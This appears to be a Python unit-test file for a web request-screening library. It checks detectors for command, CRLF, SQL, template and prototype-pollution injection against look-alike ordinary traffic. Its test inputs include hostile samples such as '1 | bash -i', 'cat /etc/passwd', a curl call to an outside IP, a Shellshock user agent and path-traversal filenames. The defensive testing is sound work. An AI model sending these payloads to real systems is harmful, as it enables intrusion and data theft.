"""Detectors added after the Strix and Shannon study and the evasion review, with the traffic each must leave alone.

Each class pairs what a signal catches with ordinary requests that look close to it, because a check is only
useful if real users don't trip it.
"""
import json
import unittest
from urllib.parse import quote

from oluso.body import MAX_ITEMS, multipart_fields
from oluso.engine import Engine, object_ids
from oluso.policy import PolicyError, load_policy
from oluso.request import Request, clean_ip, network_key
from oluso.signals import request_signals
from oluso.store import MemoryStore
from tests.helpers import CHROME_159, chrome_headers, req, rulepack

RP = rulepack()
API = "api.example.com"
SAFARI_26 = ("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) "
             "Version/26.0 Safari/605.1.15")
SAFARI_16_3 = SAFARI_26.replace("Version/26.0", "Version/16.3")
IPHONE_IN_APP = ("Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) "
                 "Mobile/15E148 [FBAN/FBIOS;FBAV/440.0]")
ANDROID_PHONE = ("Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Mobile "
                 "Safari/537.36")
ANDROID_TABLET = ("Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 "
                  "Safari/537.36")


def keys(request, **kwargs):
    return {s.key for s in request_signals(request, RP, **kwargs)}


def query(value, **kwargs):
    return req("/api/v1/items/", host=API, query="id=" + quote(value), **kwargs)


def post(data, path="/api/v1/items/", content_type="application/json", **kwargs):
    body = data if isinstance(data, str) else json.dumps(data)
    return req(path, "POST", API, chrome_headers(**{"Content-Type": content_type}), body=body, **kwargs)


class CommandInjectionTests(unittest.TestCase):
    def test_shell_commands_after_a_separator(self):
        for value in ("1; ls -la", "x | whoami", "1 && cat /etc/passwd", "$(id)", "`whoami`", "127.0.0.1; sleep 5",
                      "a\nid", "x; curl http://203.0.113.5/a", "1 | bash -i", "f.txt; cat${IFS}/etc/passwd",
                      "x || uname -a", "x;ping -c 10 127.0.0.1"):
            with self.subTest(value=value):
                self.assertIn("command_injection", keys(query(value)))

    def test_ordinary_values(self):
        for value in ("Tom & Jerry", "P&ID", "P&ID drawings", "AT&T; cat food lovers", "Q&A | id card", "salt; pepper",
                      "id", "pwd", "a,b;c", "rock|pop|jazz", "price 5 | sleep well", "dogs; cats",
                      "Use `npm install` first"):
            with self.subTest(value=value):
                self.assertNotIn("command_injection", keys(query(value)))

    def test_long_free_text_isnt_judged(self):
        text = "Steps to reproduce. " * 20 + "Then run; cat /etc/hosts"
        self.assertNotIn("command_injection", keys(post({"comment": text})))


class CrlfTests(unittest.TestCase):
    def test_line_break_then_a_header(self):
        for q in ("next=%0d%0aSet-Cookie:%20a=1", "r=%0aLocation:%20http://x", "r=%250d%250aX-Test:1",
                  "r=%E5%98%8A%E5%98%8DSet-Cookie:a"):
            with self.subTest(q=q):
                self.assertIn("crlf_injection", keys(req("/", query=q)))

    def test_line_breaks_without_a_header(self):
        for q in ("note=line1%0aline2", "a=1%0d%0a", "t=x%0a%0ay"):
            with self.subTest(q=q):
                self.assertNotIn("crlf_injection", keys(req("/", query=q)))

    def test_body_text_isnt_judged(self):
        self.assertNotIn("crlf_injection", keys(post({"message": "Hi\r\nSubject: hello"})))


class ParameterFloodTests(unittest.TestCase):
    def test_parameter_mining(self):
        mined = "&".join(f"p{n}={1000 + n}" for n in range(250))
        self.assertIn("parameter_flood", keys(req("/api/v1/items/", host=API, query=mined)))
        self.assertIn("parameter_flood", keys(post({f"p{n}": n for n in range(101)})))

    def test_a_hundred_names_and_nested_keys(self):
        self.assertNotIn("parameter_flood", keys(req("/", query="&".join(f"p{n}=1" for n in range(100)))))
        rows = [{f"col{n}": n for n in range(30)} for _ in range(50)]
        self.assertNotIn("parameter_flood", keys(post({"rows": rows, "settings": {f"k{n}": 1 for n in range(150)}})))
        self.assertNotIn("parameter_flood", keys(req("/", query="a=1&" * 300)))


class MarkerTests(unittest.TestCase):
    def test_tool_markers(self):
        self.assertIn("injection_probe", keys(post({"html": "<h1 id=\"strix-nfkc\">"})))
        self.assertIn("injection_probe", keys(post({"__proto__": {"pollutionCanary": 1}})))
        self.assertIn("ua_attack_tool", keys(req(headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0) jwt_tool"})))
        boundary = chrome_headers(**{"Content-Type": "multipart/form-data; boundary=----shannonPhp2shellProbe"})
        self.assertIn("injection_probe", keys(req("/", "POST", headers=boundary)))
        self.assertIn("injection_probe", keys(req(headers=chrome_headers(**{"User-Agent": "() { :; }; /bin/id"}))))

    def test_template_probes_in_other_engines(self):
        for value in ("<%= 7*7 %>", "{{7*'7'}}", "@(6*6)", "{{config.items()}}"):
            with self.subTest(value=value):
                self.assertIn("injection_probe", keys(post({"name": value})))

    def test_full_width_markers(self):
        self.assertIn("injection_probe", keys(post({"name": "\uff1cscript\uff1e"})))

    def test_ordinary_html_and_operators(self):
        for value in ("<p class=\"lead\">Hello</p>", "<a href=\"/online\">Go online</a>", "dollars $in cash",
                      "{{ user.name }}", "2*3 = 6"):
            with self.subTest(value=value):
                self.assertNotIn("injection_probe", keys(post({"body": value})))


class HeaderValueTests(unittest.TestCase):
    def test_ordinary_headers_and_cookies(self):
        headers = chrome_headers(
            Cookie="_ga=GA1.1.1234567890.1700000000; sessionid=abc123; consent=%7B%22ads%22%3Afalse%7D",
            Referer="https://www.example.org/search?q=rock+and+roll&page=2",
            **{"If-None-Match": 'W/"5e-abc"', "X-Client-Port": "51234", "X-Webhook-Signature": "ab" * 64})
        self.assertFalse(keys(req(headers=headers)) & {"sql_injection", "injection_probe", "oob_callback",
                                                       "deserialization_probe"})

    def test_sql_in_a_user_agent_or_referer(self):
        for name, value in (("User-Agent", CHROME_159 + "' AND SLEEP(5)--"),
                            ("Referer", "https://a.example/?id=1 UNION SELECT NULL,NULL--")):
            with self.subTest(name=name):
                self.assertIn("sql_injection", keys(req(headers=chrome_headers(**{name: value}))))


class FetchMetadataTests(unittest.TestCase):
    def test_safari_versions_and_web_views(self):
        self.assertIn("no_fetch_metadata", keys(req(headers={"User-Agent": SAFARI_26, "Accept-Language": "en"})))
        for ua in (SAFARI_16_3, IPHONE_IN_APP):
            with self.subTest(ua=ua):
                self.assertNotIn("no_fetch_metadata", keys(req(headers={"User-Agent": ua, "Accept-Language": "en"})))
        self.assertNotIn("no_fetch_metadata", keys(req(headers={
            "User-Agent": SAFARI_26, "Accept-Language": "en", "Sec-Fetch-Site": "none", "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-Dest": "document"})))

    def test_plain_http_skips_fetch_metadata(self):
        bare = {"User-Agent": CHROME_159, "Accept-Language": "en"}
        self.assertIn("no_fetch_metadata", keys(req(headers=bare, scheme="https")))
        self.assertNotIn("no_fetch_metadata", keys(req(headers=bare, scheme="http")))

    def test_same_origin_with_matching_origin(self):
        for origin, extra in (("https://api.example.com", {}), ("https://api.example.com:8443", {}),
                              ("https://public.example.com", {"X-Forwarded-Host": "public.example.com"}),
                              ("null", {})):
            with self.subTest(origin=origin):
                headers = chrome_headers(Origin=origin, **extra)
                self.assertNotIn("fetch_metadata_mismatch", keys(req(host=API, headers=headers)))
        cross = chrome_headers(Origin="https://app.example.com", **{"Sec-Fetch-Site": "same-site"})
        self.assertNotIn("fetch_metadata_mismatch", keys(req(host=API, headers=cross)))


class ClientHintTests(unittest.TestCase):
    def test_mobile_hint_on_phones_tablets_and_desktops(self):
        phone = chrome_headers(ANDROID_PHONE, platform='"Android"', **{"Sec-Ch-Ua-Mobile": "?1"})
        tablet = chrome_headers(ANDROID_TABLET, platform='"Android"')  # Sec-Ch-Ua-Mobile: ?0
        for headers in (phone, tablet, chrome_headers()):
            with self.subTest(ua=headers["User-Agent"]):
                self.assertNotIn("client_hints_mismatch", keys(req(headers=headers)))
        desktop_says_mobile = chrome_headers(**{"Sec-Ch-Ua-Mobile": "?1"})
        self.assertIn("client_hints_mismatch", keys(req(headers=desktop_says_mobile)))

    def test_missing_hints_only_on_desktop_chrome(self):
        for ua in (ANDROID_PHONE, "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:150.0) Gecko/20100101 Firefox/150.0",
                   SAFARI_26):
            with self.subTest(ua=ua):
                headers = {k: v for k, v in chrome_headers(ua).items() if not k.startswith("Sec-Ch-Ua")}
                self.assertNotIn("client_hints_missing", keys(req(headers=headers, scheme="https")))

    def test_cors_preflight_carries_no_hints(self):
        # Seen in real logs: Chrome sends the Sec-Fetch headers, Origin, and Accept-Language on a preflight, but no
        # client hints.
        sent = chrome_headers(**{"Sec-Fetch-Site": "cross-site", "Origin": "https://app.example.org",
                                 "Access-Control-Request-Method": "POST"})
        preflight = {k: v for k, v in sent.items() if not k.startswith("Sec-Ch-Ua")}
        self.assertNotIn("client_hints_missing", keys(req(method="OPTIONS", headers=preflight, scheme="https")))
        self.assertIn("client_hints_missing", keys(req(method="POST", headers=preflight, scheme="https")))


class UrlSchemeTests(unittest.TestCase):
    def test_app_schemes_and_ordinary_text(self):
        for value in ("myapp://oauth2redirect", "com.example.app://callback?code=1", "note:/path", "c:\\temp\\x",
                      "see https://www.example.org/docs"):
            with self.subTest(value=value):
                self.assertFalse(keys(post({"redirect_uri": value})) & {"single_label_url", "internal_url",
                                                                         "ip_literal_url"})

    def test_internal_hosts_under_any_scheme(self):
        for value in ("myapp://127.0.0.1/", "redis://10.0.0.5:6379/0", "HTTPS:\\\\169.254.169.254\\latest"):
            with self.subTest(value=value):
                self.assertIn("internal_url", keys(post({"url": value})))

    def test_scheme_less_url_only_as_a_whole_value(self):
        self.assertNotIn("internal_url", keys(post({"path": "docs//10.0.0.5/notes"})))


class CrashTests(unittest.TestCase):
    def test_huge_version_numbers_dont_raise(self):
        huge = "1" * 4400
        for headers in (chrome_headers(**{"Sec-Ch-Ua": f'"Chromium";v="{huge}"'}),
                        chrome_headers(CHROME_159.replace("159.0.0.0", huge + ".0.0.0")),
                        {"User-Agent": f"Mozilla/5.0 (X11; Linux x86_64; rv:{huge}) Gecko/20100101 Firefox/{huge}"}):
            with self.subTest(ua=headers["User-Agent"][:40]):
                with self.assertNoLogs("oluso", "ERROR"):
                    self.assertNotIn("check_error", keys(req(headers=headers)))


class UnreadInputTests(unittest.TestCase):
    def test_body_the_adapter_didnt_pass_on(self):
        self.assertIn("unread_input", keys(req("/", "POST", body="", body_complete=False)))

    def test_more_values_than_oluso_reads(self):
        self.assertIn("unread_input", keys(post({"ids": list(range(MAX_ITEMS + 10))})))
        self.assertNotIn("unread_input", keys(post({"ids": list(range(500))})))

    def test_json_nested_past_the_caps(self):
        for body in ("[" * 40 + "]" * 40, "[" * 60000):  # past MAX_DEPTH, and past what json itself accepts
            with self.subTest(depth=body.count("[")):
                found = keys(post(body))
                self.assertIn("unread_input", found)
                self.assertNotIn("check_error", found)
        self.assertNotIn("unread_input", keys(post("[" * 20 + "]" * 20)))

    def test_json_past_512_levels_reads_the_same_on_every_python(self):
        def reason(body):
            return [s.reason for s in request_signals(post(body), RP) if s.key == "unread_input"]
        deep = ["JSON nested deeper than a parser accepts"]
        for body in ("[" * 513 + "]" * 513, "[" * 600, '{"a":' * 513 + "1" + "}" * 513):
            with self.subTest(depth=body.count("[") + body.count("{")):
                self.assertEqual(reason(body), deep)
        self.assertEqual(reason("[" * 512 + "]" * 512), ["more fields or nesting than Oluso reads"])
        self.assertEqual(reason('["a' + "[" * 600 + '"]'), [])  # brackets inside a string nest nothing


class BodyTests(unittest.TestCase):
    def test_multipart_file_parts_give_their_names(self):
        body = ('--b\r\nContent-Disposition: form-data; name="a"\r\n\r\n1\r\n'
                '--b\r\nContent-Disposition: form-data; name="f"; filename="../../x.php"\r\n'
                'Content-Type: application/octet-stream\r\n\r\n<?php ?>\r\n--b--\r\n')
        self.assertEqual(multipart_fields(body, "multipart/form-data; boundary=b"),
                         [("a", "1", False), ("f", "../../x.php", True)])
        found = keys(post(body, content_type="multipart/form-data; boundary=b"))
        self.assertIn("injection_probe", found)  # ../../ in the file name

    def test_json_body_with_a_form_content_type_is_read_both_ways(self):
        found = keys(post('{"__proto__": {"a": 1}}', content_type="application/x-www-form-urlencoded"))
        self.assertIn("prototype_pollution", found)


class RequestTests(unittest.TestCase):
    def test_addresses(self):
        self.assertEqual(clean_ip(" ::ffff:203.0.113.5 "), "203.0.113.5")
        self.assertEqual(clean_ip("2a00:1:2:3::1"), "2a00:1:2:3::1")
        self.assertEqual(network_key("2a00:1:2:3:aaaa::1"), "2a00:1:2:3::/64")
        self.assertEqual(network_key("203.0.113.5"), "203.0.113.5")
        self.assertEqual(network_key(""), "")

    def test_cookies_and_overrides(self):
        r = Request.build("GET", "API.example.com.:443", "/", {"Cookie": "s=1; t=2; s=3",
                                                                "X-HTTP-Method-Override": "delete"})
        self.assertEqual(r.host, "api.example.com")
        self.assertEqual(r.cookie("s"), "3")
        self.assertEqual(r.cookies("s"), [("s", "1"), ("s", "3")])
        self.assertEqual(r.method_override, "DELETE")


class ObjectIdTests(unittest.TestCase):
    def test_lists_suffixes_and_bodies(self):
        self.assertEqual(object_ids(req("/api/orders/5.json")), ["5"])
        self.assertEqual(object_ids(req("/api/orders/", query="id=1,2,2")), ["1", "2"])
        self.assertEqual(object_ids(req("/api/orgs/7/orders/", query="id=1,2")), ["7/1", "7/2"])
        body = json.dumps({"query": "q", "variables": {"orderId": "9"}})
        self.assertEqual(object_ids(req("/graphql", "POST", body=body)), ["9"])
        self.assertEqual(object_ids(req("/api/v1.2/report.pdf")), [])


class ProbeLimitTests(unittest.TestCase):
    POLICY = {"version": "p", "mode": "enforce", "session_keys": ["sessionid"],
              "routes": [{"name": "hook", "path_prefix": "/hook/", "kind": "machine"}]}

    def setUp(self):
        self.now = 1_800_000_000.0
        self.engine = Engine(load_policy(self.POLICY), RP, clock=lambda: self.now)

    def send(self, request):
        decision = self.engine.decide(request)
        self.engine.record_outcome(request, decision, 403 if decision.blocked else 200)
        return decision

    def test_three_stopped_probes_flag_the_sender(self):
        for value in ("1 OR 1=1", "1 UNION SELECT 1,2", "1 AND SLEEP(5)"):
            self.assertEqual(self.send(query(value, ip="198.51.100.7")).verdict, "block")
        clean = self.send(req("/api/v1/items/", host=API, ip="198.51.100.7"))
        self.assertEqual(clean.verdict, "block")
        self.assertIn("flagged_actor", [s.key for s in clean.signals])
        self.assertEqual(self.send(req("/api/v1/items/", host=API, ip="198.51.100.8")).verdict, "allow")

    def test_the_session_is_flagged_too(self):
        cookie = chrome_headers(Cookie="sessionid=s1")
        for n, value in enumerate(("1 OR 1=1", "1 UNION SELECT 1,2", "1 AND SLEEP(5)")):
            self.send(query(value, ip=f"198.51.100.{n + 1}", headers=cookie))
        self.assertEqual(self.send(req("/", host=API, ip="198.51.100.50", headers=cookie)).verdict, "block")

    def test_ipv6_senders_count_by_network(self):
        for n, value in enumerate(("1 OR 1=1", "1 UNION SELECT 1,2", "1 AND SLEEP(5)")):
            self.send(query(value, ip=f"2a00:1:2:3::{n + 1:x}"))
        self.assertEqual(self.send(req("/", host=API, ip="2a00:1:2:3::99")).verdict, "block")

    def test_weak_signals_and_machine_routes_dont_count(self):
        for _ in range(5):  # injection_probe alone scores 50, under the challenge line, so it's allowed
            self.assertEqual(self.send(post({"a": "<script"}, ip="198.51.100.9")).verdict, "allow")
        self.assertEqual(self.send(req("/", host=API, ip="198.51.100.9")).verdict, "allow")
        hook = {"User-Agent": "gateway/1.0", "Content-Type": "application/json"}
        for _ in range(5):
            self.send(req("/hook/", "POST", API, hook, body='{"q": "1 OR 1=1"}', ip="192.0.2.10"))
        self.assertEqual(self.send(req("/hook/", "POST", API, hook, body="{}", ip="192.0.2.10")).verdict, "allow")

    def test_window_and_off_switch(self):
        for value in ("1 OR 1=1", "1 UNION SELECT 1,2"):
            self.send(query(value, ip="198.51.100.7"))
        self.now += 3601
        self.send(query("1 AND SLEEP(5)", ip="198.51.100.7"))
        self.assertEqual(self.send(req("/", host=API, ip="198.51.100.7")).verdict, "allow")
        engine = Engine(load_policy(dict(self.POLICY, probe_limit=0)), RP, clock=lambda: self.now)
        for value in ("1 OR 1=1", "1 UNION SELECT 1,2", "1 AND SLEEP(5)"):
            engine.decide(query(value, ip="198.51.100.7"))
        self.assertEqual(engine.decide(req("/", host=API, ip="198.51.100.7")).verdict, "allow")

    def test_policy_values_are_checked(self):
        for bad in ({"probe_limit": -1}, {"probe_limit": "3"}, {"probe_window": 0}):
            with self.subTest(bad=bad):
                with self.assertRaises(PolicyError):
                    load_policy(dict(self.POLICY, **bad))


class StoreTests(unittest.TestCase):
    def test_keys_used_once_go_first(self):
        store = MemoryStore(max_keys=10)
        for n in range(5):
            for _ in range(3):
                store.hit(f"active{n}", 600, 1.0)
        store.flag("flag", 600, "block|x", 1.0)
        for n in range(100):
            store.hit(f"once{n}", 600, 2.0)
        self.assertEqual([store.count(f"active{n}", 600, 3.0) for n in range(5)], [3] * 5)
        self.assertEqual(store.flag_reason("flag", 3.0), "block|x")
        self.assertEqual(store.count("once0", 600, 3.0), 0)


if __name__ == "__main__":
    unittest.main()
